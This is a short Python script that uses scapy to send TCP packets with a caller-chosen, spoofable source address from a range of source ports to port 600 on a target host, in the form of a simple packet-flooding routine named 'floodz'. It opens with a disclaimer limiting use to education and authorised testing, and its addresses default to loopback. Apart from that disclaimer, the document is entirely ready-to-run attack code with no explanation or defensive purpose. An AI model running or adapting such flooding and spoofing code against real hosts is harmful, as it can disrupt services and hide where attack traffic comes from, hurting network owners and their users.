# For education and authorised testing only; only run against systems you
# own or have written permission to test.

from scapy.all import *

def floodz(source,target):
    for source_p in range(100,150):
        IPlayer = IP(src=source,dst=target)
        TCPlayer = TCP(sport=source_p,dport=600)
        pkt = IPlayer / TCPlayer
        send(pkt)

source = "127.0.0.1"
# Send only to a host you own or are authorised to test. Default: loopback.
TARGET = "127.0.0.1"
floodz(source, TARGET)
